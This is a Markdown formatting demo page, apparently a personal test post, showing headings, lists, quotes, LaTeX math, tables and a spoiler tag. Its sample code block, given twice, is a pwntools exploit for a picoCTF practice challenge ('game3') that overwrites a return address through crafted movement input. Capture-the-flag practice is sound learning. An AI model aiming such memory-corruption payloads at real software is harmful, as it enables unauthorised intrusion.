# 基礎文字
basic
~~strike~~
*Italic*
**bold**

# 引用

> 單行引用

> first
>> second
>>> thrid

# list

## generic list

- aaa
- bbb

- aaa
  - qqq
  - www
- bbb
  - ccc

## numberic list
1. aaa
2. bbb

巢狀

1. aaa
    1. aaa
    2. bbb
2. aaa
    1. aaa

# code block

```py
from pwn import *

exe = ELF('./game3')

io = process('./game3')
io = remote('rhea.picoctf.net', 58139)

def solve_a_level():
    io.sendline(b'w'*3 + b'a' * 4 + b'aw' + b'a' * 3 + b's' + b'p')

def return_to(a):
    payload = b'w' * 3 + b'a' * 4 + b'aw' + b'a' * 3
    payload += b's' + b'a' * (0x2f) + b'l' + a + b'w'
    io.sendline(payload)


for _ in range(3): 
    solve_a_level()

return_to(b'\x79')
payload = b'w' * 3 + b'a' * 4 + b'aw' + b'a' * 3
payload += b's' + b'a' * (0x2f + 0x04) + b'l\xfe' + b'w'
io.sendline(payload)
#return_to(b'\xfe')
io.interactive()
```

# math

$$
\begin{aligned}
\int_0^\pi (V-S)^2
&= \int_0^\pi dx\, V^2
- 2 \sum_n a_n \int_0^\pi dx\, V\sin(nx)
+ \sum_{n,m} a_n a_m \int_0^\pi dx\, \sin(nx)\sin(mx)
\\
&= \frac{\pi}{2}
- 2\sum_n a_n\left(\frac{\pi}{2}a_n\right)
+ \sum_n \frac{\pi}{2}a_n^2
\\
&= \frac{\pi}{2}
- \frac{\pi}{2}\sum_n a_n^2.
\end{aligned}
$$


# checklist
- [x] completed
- [ ] working

# image
![image](/images/thumb-1920-971519.png)
# hyperlink
[google](https://google.com)

# table 
| c1 | c2 |
| -- | -- |
| hello |  hello |


<details>

<summary>簡單程式</summary>
    
```py

from pwn import *

exe = ELF('./game3')

io = process('./game3')
io = remote('rhea.picoctf.net', 58139)

def solve_a_level():
    io.sendline(b'w'*3 + b'a' * 4 + b'aw' + b'a' * 3 + b's' + b'p')

def return_to(a):
    payload = b'w' * 3 + b'a' * 4 + b'aw' + b'a' * 3
    payload += b's' + b'a' * (0x2f) + b'l' + a + b'w'
    io.sendline(payload)


for _ in range(3): 
    solve_a_level()

return_to(b'\x79')
payload = b'w' * 3 + b'a' * 4 + b'aw' + b'a' * 3
payload += b's' + b'a' * (0x2f + 0x04) + b'l\xfe' + b'w'
io.sendline(payload)
#return_to(b'\xfe')
io.interactive()

```

</details>

||hidden content|| 
